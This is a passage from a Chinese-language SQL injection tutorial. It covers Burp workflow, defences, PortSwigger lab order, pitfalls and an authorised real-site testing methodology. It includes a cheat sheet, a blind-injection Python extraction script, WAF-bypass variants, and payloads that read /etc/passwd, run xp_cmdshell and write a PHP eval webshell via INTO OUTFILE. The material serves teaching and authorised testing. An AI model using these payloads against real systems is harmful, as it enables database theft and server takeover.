常用 tamper 一句话记：`space2comment` 空格→注释、`between` 等号→BETWEEN、`randomcase` 随机大小写、`charencode` URL 编码、`apostrophemask` 引号→UTF-8 全角、`versionedkeywords` 关键字包进 `/*!...*/`。

## 17. Burp 手工流程

1. 浏览器挂代理，把目标站点的每个请求都过一遍 Proxy → HTTP history。
2. 对每个带参数的请求，右键 **Send to Repeater**。
3. 在 Repeater 里按第 2 章的 5 类探针逐个打，看 Response 的长度/状态码/关键字差异。
4. 有回显 → UNION；有报错 → 报错注入；只有 true/false → 布尔；啥都没有 → 时间/OAST。
5. 用 **Intruder** 跑字符集（Sniper + payload 列表 = `a-z0-9`），或直接上 sqlmap。
6. 盲注阶段用 **Turbo Intruder** 或自己写 Python（requests + 二分），比 Intruder 快一个数量级。
7. 拿到库名 → 表名 → 字段 → 数据，边拿边记，别在 Repeater 里迷路。

## 18. 怎么防

按有效性排序：

1. **参数化查询 / 预编译**（唯一根治）：`SELECT * FROM users WHERE id=?`，值永远不进入 SQL 文本。Java 的 PreparedStatement、PHP 的 PDO prepare、Python 的 cursor.execute 参数元组都是这个。
2. **ORM / 查询构造器**：也要注意 `whereRaw`、`orderBy($userInput)` 这类拼接点，ORM 不是免死金牌。
3. **白名单**：表名、列名、排序方向这些**没法参数化**的位置，只允许固定枚举值。
4. **最小权限**：应用账号只给 SELECT/INSERT/UPDATE 需要的表，不给 FILE、不给 DROP、不给 sa。
5. **关闭详细报错**：生产环境不要回显 SQL 错误（`display_errors=Off`，统一错误页）。
6. **输入校验**：类型、长度、格式（数字就强转 int），减少攻击面但不是根治。
7. **WAF**：只能当纵深防御，绕法是公开的。
8. **审计与监控**：慢查询、异常 SQL、`information_schema` 访问告警。

反面教材（都真实存在）：

```php
$sql = "SELECT * FROM users WHERE name='" . $_GET['name'] . "'";   // 直接拼，死
$sql = "SELECT * FROM users WHERE name='" . addslashes($_GET['name']) . "'"; // 宽字节/数字型仍可能死
$sql = "SELECT * FROM users ORDER BY " . $_GET['sort'];          // 列名不能参数化，必须白名单
```

## 19. PortSwigger 靶场清单与通关顺序

按技术分组（难度以靶场页面标注为准；链接都在 `portswigger.net/web-security/sql-injection/...` 下）：

**入门（Apprentice）**

1. WHERE 子句取隐藏数据（`lab-retrieving-hidden-data`）
2. 登录绕过（`lab-login-bypass`）
3. 查数据库版本 — Oracle（`lab-querying-database-version-oracle`）
4. 查数据库版本 — MySQL/MSSQL（`lab-querying-database-version-mysql-microsoft`）
5. 列表内容 — 非 Oracle（`lab-listing-database-contents-non-oracle`）
6. 列表内容 — Oracle（`lab-listing-database-contents-oracle`）
7. UNION 定列数（`lab-determining-number-of-columns`）
8. UNION 找文本列（`lab-finding-column-containing-text`）
9. UNION 取其他表数据（`lab-retrieving-data-from-other-tables`）
10. UNION 单列取多值（`lab-retrieving-multiple-values-in-single-column`）

**进阶（Practitioner）**

11. 布尔盲注 — 条件响应（`blind/lab-conditional-responses`）
12. 盲注 — 条件报错（`blind/lab-conditional-errors`）
13. 盲注 — 时间延时（`blind/lab-time-delays`）
14. 盲注 — 时间延时取数据（`blind/lab-time-delays-info-retrieval`）
15. 盲注 — 带外交互（`blind/lab-out-of-band-interaction`）
16. 盲注 — 带外取数据（`blind/lab-out-of-band-data-exfiltration`）
17. XML 实体编码绕 WAF（`lab-filter-bypass-via-xml-encoding`）

**建议顺序**：1→2 → 7→8→9→10 → 3→4→5→6 → 11→12 → 13→14 → 15→16 → 17。
先手打 1、2、7、9（建立手感），再碰盲注；盲注一定先手写二分脚本，别直接 sqlmap。

## 20. 一页速查表

```text
【探测】      '  /  AND 1=1  vs  AND 1=2  /  SLEEP(5)  /  Collaborator
【定列数】    ORDER BY n 直到报错   |   UNION SELECT NULL...
【找回显】    逐列换成 'a'
【取数据】    UNION SELECT username,password FROM users
【单列拼接】  GROUP_CONCAT(a,0x3a,b)  /  a||b  /  a+b
【库版本】    @@version | version() | sqlite_version() | v$version
【列表】      information_schema.tables/columns | all_tables | sqlite_master
【报错】      EXTRACTVALUE(1,CONCAT(0x7e,(SELECT ...)))
【布尔】      AND ASCII(SUBSTR((SELECT ...),1,1))>77
【时间】      IF(cond,SLEEP(5),0) | WAITFOR DELAY '0:0:5' | pg_sleep(5)
【带外】      xp_dirtree //d/  |  UTL_INADDR  |  COPY TO PROGRAM
【堆叠】      '; EXEC xp_cmdshell 'whoami'-- -
【读文件】    LOAD_FILE('/etc/passwd') | pg_read_file | OPENROWSET
【写文件】    INTO OUTFILE '/var/www/html/s.php'
【命令】      xp_cmdshell | COPY TO PROGRAM | UDF | dbms_java
【绕 WAF】    大小写 / **/ / /*! */ / %09 / 0x / CHAR() / && || / LIKE
```

## 21. 常见坑（血泪版）

1. **MySQL 的 `--` 后面必须有空格**，否则不是注释。URL 里写成 `-- -` 或 `--+`。
2. **`#` 在 URL 里是片段分隔符**，必须写 `%23`，否则根本没发给服务器。
3. **`+` 只在 query string 里代表空格**，放 body 里就是加号本身。
4. **`ORDER BY` 报错不一定到列数上限**：也可能是列名不存在、类型问题。先用 `UNION SELECT NULL...` 交叉验证。
5. **UNION 两边列数必须相等、类型要兼容**；数字列塞字符串会整条查询报错，看起来像「没注入」。
6. **`information_schema` 在 MySQL 5.7 之后表名可能大小写敏感**，Linux 上尤其。
7. **`GROUP_CONCAT` 默认长度 1024**，超了会被截断（`SET SESSION group_concat_max_len=999999`）。
8. **`EXTRACTVALUE`/`UPDATEXML` 在 MySQL 8.0.33+ 已移除**，新版本改用报错替代或盲注。
9. **SQLite 没有 `SLEEP`、没有 `information_schema`**，盲注用 `unicode(substr(...))`，元数据查 `sqlite_master`。
10. **盲注别用「长度」当唯一判据**：页面压缩、广告、时间戳都会让长度抖动；优先看稳定特征（登录成功跳转、特定字符串出现）。
11. **二次注入的转义是「存的时候」做的**，取出来再拼照样死。
12. **PDO 的模拟预处理**（`ATTR_EMULATE_PREPARES=true`）在旧版本仍有拼接风险，宽字节能打。

## 22. 真实站点实战全流程（从发现到收尾）

靶场是「已知有注入，去找 payload」；真实站点是「不知道有没有，先证明有，再证明能拿到什么」。流程完全不同。下面按时间顺序走一遍，每步给判断标准和止损点。

> 前提：**必须有书面授权**（项目 SOW、漏洞赏金范围、学校靶场声明）。范围外的域名、越权拿数据、写文件、改数据，都不属于「测试」。

### 22.1 第 0 步：先定边界（10 分钟）

- 允许的域名/IP/端口、允许的时间窗、允许的手法（能不能用 sqlmap、能不能时间盲注、能不能读文件）。
- 明确**禁止**：DROP/UPDATE/DELETE、`INTO OUTFILE`、`xp_cmdshell`、大批量拖库。
- 准备记录：Burp 项目文件 + 一个 Markdown 记时间线（时间、请求、响应特征、结论）。
- 真实项目里「证明」比「拿全」重要：一行管理员哈希就够写报告，不需要 10 万条用户数据。

### 22.2 第 1 步：枚举所有入口（不要只盯一个参数）

1. 浏览器手动点一遍站点，Burp 开着 Proxy，把 history 全收下来。
2. 在 history 里筛出**所有带参数的请求**：GET 的 query、POST 的 body、JSON、Cookie、自定义头。
3. 重点看这几类参数名：`id`、`uid`、`pid`、`page`、`cat`、`sort`、`order`、`filter`、`search`、`q`、`lang`、`date`、`export`、`report`、`ajax`、`callback`。
4. 找**隐藏参数**：JS 文件里搜 `ajax`、`fetch`、`$.get`、`/api/`，把代码里出现但页面没暴露的参数补进清单。
5. 找**老接口**：`/api/v1/`、`/api/v2/`、`?debug=1`、`?test=1`、`*.php.bak`、Swagger/`/docs`。
6. 用 Burp 的 **Param Miner** 插件跑一遍隐藏参数（它会对每个请求爆破常见参数名）。

产出：一张表，列 = 请求、参数、位置（query/body/cookie/header）、当前值。这张表就是后面逐个探针的工作单。

### 22.3 第 2 步：建立基线（这一步 90% 的人跳过，然后误判）

对每个参数，先原样发 3 次，记录：

- 状态码
- 响应长度（Burp 里直接看）
- 响应时间
- 一个稳定关键词（比如「共 12 条」「登录成功」）

**为什么要 3 次**：真实站点有广告、时间戳、随机推荐、CDN 缓存，长度会抖。只发一次就下结论，后面全是误判。

破缓存技巧：加一个随机参数 `&_=1730000000`，绕过 CDN/页面缓存，保证你看到的是实时结果。

### 22.4 第 3 步：五类探针，逐个参数打（每个参数 2 分钟）

顺序不能乱，从「最便宜」到「最贵」：

| 顺序  | 探针                              | 期望              | 说明          |
| --- | ------------------------------- | --------------- | ----------- |
| 1   | `'`                             | 500 / 报错 / 长度突变 | 最便宜，先看有没有反应 |
| 2   | `' AND '1'='1` 与 `' AND '1'='2` | 两者响应不同          | 布尔对，确认可控    |
| 3   | `' AND SLEEP(5)-- -`            | 慢 5 秒           | 确认能执行函数     |
| 4   | `' UNION SELECT NULL-- -`       | 列数不对会报错         | 为联合注入做准备    |
| 5   | Collaborator 域名                 | DNS 回连          | 前面都不行才用     |

**判断表**：

| 现象                   | 说明          | 下一步                      |
| -------------------- | ----------- | ------------------------ |
| 单引号后 500，页面带 SQL 语法错 | 字符型，报错可用    | 直接读报错定库类型                |
| 单引号后正常，但内容变少         | 可能被转义/过滤    | 试 `''`、`%bf%27`、`%df%27` |
| `1=1` 与 `1=2` 长度不同   | 布尔盲注可行      | 写二分脚本                    |
| 两者都 500              | 闭合方式不对      | 换 `"`、`')`、`'))`、不加引号    |
| 稳定慢 5 秒              | 时间盲注可行      | 先测基线，再二分                 |
| 403 或自定义拦截页          | WAF         | 降速、换编码、换参数、换 HTTP 方法     |
| 200 但内容完全不变          | 可能是缓存或参数没生效 | 加随机参数、换 POST、看是否被前端拦截    |

### 22.5 第 4 步：判断数据库类型（三条路，从快到慢）

**路线 A：读报错（最快，有报错就一定先看这个）**

| 报错特征                                                                         | 数据库             |
| ---------------------------------------------------------------------------- | --------------- |
| `You have an error in your SQL syntax`                                       | MySQL / MariaDB |
| `Unclosed quotation mark after the character string`、`Incorrect syntax near` | MSSQL           |
| `ORA-00933`、`ORA-01756`、`quoted string not properly terminated`              | Oracle          |
| `syntax error at or near`、`unterminated quoted string`                       | PostgreSQL      |
| `SQLite3::query(): near ...`、`unrecognized token`                            | SQLite          |

**路线 B：版本函数（无报错时用，靠布尔差异）**

```sql
' AND @@version IS NOT NULL-- -        -- MySQL / MSSQL 为真
' AND version() IS NOT NULL-- -         -- MySQL / PostgreSQL 为真
' AND sqlite_version() IS NOT NULL-- -  -- SQLite 为真
' AND (SELECT banner FROM v$version WHERE ROWNUM=1) IS NOT NULL-- -  -- Oracle
```

哪个让页面变「真」，就是哪个库。注意：Oracle 必须带 `FROM`，MySQL 不允许 `FROM dual` 之外的花样写法，报错信息会告诉你。

**路线 C：语法特征（前两条都被 WAF 挡时）**

| 特征                          | MySQL | MSSQL | PostgreSQL | Oracle | SQLite |
| --------------------------- | ----- | ----- | ---------- | ------ | ------ |
| `#` 注释                      | 支持    | 不支持   | 不支持        | 不支持    | 不支持    |
| `LIMIT 1`                   | 支持    | 不支持   | 支持         | 不支持    | 支持     |
| `TOP 1`                     | 不支持   | 支持    | 不支持        | 不支持    | 不支持    |
| `ROWNUM`                    | 不支持   | 不支持   | 不支持        | 支持     | 不支持    |
| `information_schema.tables` | 支持    | 支持    | 支持         | 不支持    | 不支持    |
| 字符串用 `+` 拼                  | 不支持   | 支持    | 不支持        | 不支持    | 不支持    |

判出类型后立刻记下来，后面所有 payload 都按这个库的语法写，别混。

### 22.6 第 5 步：侦察权限与能力（决定天花板）

```sql
-- 当前用户 / 是否 DBA
' AND (SELECT current_user()) IS NOT NULL-- -       -- MySQL
' AND IS_SRVROLEMEMBER('sysadmin')=1-- -            -- MSSQL
' AND (SELECT current_user) IS NOT NULL-- -         -- PostgreSQL

-- 能不能读文件
' AND LOAD_FILE('/etc/passwd') IS NOT NULL-- -      -- MySQL
' AND (SELECT pg_read_file('/etc/passwd',0,10)) IS NOT NULL-- -  -- PostgreSQL

-- MySQL 专属信息
' AND @@datadir IS NOT NULL-- -
' AND @@secure_file_priv IS NOT NULL-- -            -- 5.7+，值为空才容易写文件
' AND @@version_compile_os IS NOT NULL-- -
```

这一步决定你后面是「只能拖库」还是「能读源码/写 shell」。真实项目里**到这一步就该停**，除非授权明确允许进一步。

### 22.7 第 6 步：取数据（按价值排序，不按表排序）

优先级：

1. 当前库名 → 表名清单（`information_schema.tables`）。
2. 找**高价值表**：`users`、`admin`、`members`、`orders`、`payment`、`config`、`settings`、`api_keys`、`sessions`。
3. 看列名（`information_schema.columns`），挑 `username`、`password`、`email`、`role`、`token`、`reset_token`。
4. 取**一行**做证明（`LIMIT 1`），确认能读到再决定要不要继续。
5. 需要统计量时用 `COUNT(*)`，不要 `SELECT *` 全拖。

盲注脚本骨架（Python + requests，二分 + 重试）：

```python
import requests, time

URL = "https://target/item?id=1"
HEADERS = {"Cookie": "session=..."}

def ask(cond):
    payload = f"1' AND ({cond})-- -"
    for _ in range(3):                     # 失败重试，真实网络会抖
        try:
            t0 = time.time()
            r = requests.get(URL, params={"id": payload}, headers=HEADERS, timeout=15)
            return "登录成功" in r.text or (time.time()-t0) > 4
        except Exception:
            time.sleep(1)
    return False

def extract(expr, pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if ask(f"ASCII(SUBSTR(({expr}),{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)
```

注意 `f"..."` 里的花括号是 Python 的，别和 SQL 的 `{}` 搞混；请求间隔至少 0.3 秒，别把人家库打挂。

### 22.8 第 7 步：决定停在哪（这是专业和莽夫的分界线）

| 已有能力      | 建议动作                                       |
| --------- | ------------------------------------------ |
| 只读到库名/表名  | 够写「存在注入」，补一条 `version()` 证明                |
| 读到一行用户数据  | 够写「数据泄露」，**打码后**放进报告                       |
| 有 FILE 权限 | 只在授权允许时读一个无害文件（`/etc/hostname`）证明，不写 shell |
| 是 DBA     | 记录 `current_user`，停手，报告里标「可提权」             |
| 能命令执行     | 除非授权明确，否则**不要执行**，只证明路径存在                  |

真实项目里越界一步，报告就从「高危漏洞」变成「违规测试」。

### 22.9 第 8 步：收尾与报告（很多人漏掉，但这是交付物）

1. **清理**：删掉你上传的任何测试文件、恢复改过的配置；确认没有留下 webshell。
2. **证据**：每个结论配「请求 + 响应」截图或 Burp 保存项，敏感字段打码。
3. **时间线**：什么时候发现、什么时候验证、什么时候停手。
4. **影响**：不要写「可导致数据泄露」这种空话，写「可读取 users 表 3.2 万条记录的用户名与 bcrypt 哈希」。
5. **修复**：参数化查询 + 该接口的具体代码位置 + 最小权限建议。
6. **复测**：修复后重放同一条 payload，确认已失效。

### 22.10 真实站点和靶场的 6 个差别

1. **WAF 会挡**：靶场随便打，真实站点第三发就开始 403。降速、换编码、换参数，别硬刚。
2. **有速率限制**：盲注脚本要加 sleep，线程别超过 2。
3. **数据量大**：`SELECT *` 会超时/被截断，一律 `LIMIT` + `COUNT`。
4. **连接池/超时**：`SLEEP(30)` 会被网关掐断，用 5 秒。
5. **主从延迟**：刚写的数据读不到，别以为是注入失败。
6. **缓存**：CDN 缓存会让两次请求完全一样，加随机参数破缓存。

### 22.11 全流程 checklist（打印版）

```text
[ ] 授权范围确认，禁止手法写下来
[ ] Burp 开，history 收全，参数清单列出来
[ ] 每个参数 3 次基线（码/长度/时间/关键词）
[ ] 单引号探针 --> 有无报错
[ ] 布尔对 1=1 / 1=2 --> 有无差异
[ ] 定闭合方式（' / " / ') / 无引号）
[ ] 定数据库类型（报错 --> 版本函数 --> 语法特征）
[ ] 权限侦察（current_user / DBA / FILE）
[ ] 库名 --> 表名 --> 列名 --> 一行数据
[ ] 判断停手点，不越界
[ ] 清理测试痕迹
[ ] 报告：请求响应 + 影响 + 修复 + 复测
```

---

## 附录 A：payload 字典

### A.1 闭合探测

```text
'
"
')
'))
';
'-- -
'#
'/*
%27
%df%27
```

### A.2 布尔/时间

```text
' AND 1=1-- -
' AND 1=2-- -
' AND '1'='1
' AND '1'='2
' AND SLEEP(5)-- -
' AND IF(1=1,SLEEP(5),0)-- -
'; WAITFOR DELAY '0:0:5'-- -
' AND pg_sleep(5)-- -
```

### A.3 联合

```text
' ORDER BY 1-- -
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT 1,2,3-- -
' UNION SELECT username,password FROM users-- -
' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables-- -
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
```

### A.4 报错

```text
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))-- -
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT user())),1)-- -
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CAST((SELECT version()) AS int)-- -
```

### A.5 写 shell

```text
' UNION SELECT '<?php eval($_POST[0]);?>' INTO OUTFILE '/var/www/html/x.php'-- -
' UNION SELECT 0x3c3f706870206576616c28245f504f53545b305d293b3f3e INTO DUMPFILE '/var/www/html/x.php'-- -
```

### A.6 绕 WAF 变形（同一个 UNION SELECT）

```text
UNION SELECT
union select
UnIoN SeLeCt
UNION/**/SELECT
/*!UNION*//*!SELECT*/
UNION%0aSELECT
UNION%09SELECT
UNION(SELECT
```

---

最后一句：SQL 注入的所有花招，本质只有两件事——**闭合上下文**（让前半句合法）和**改写语义**（让查询替你干活）。把这两件事想清楚，剩下的都是语法差异。
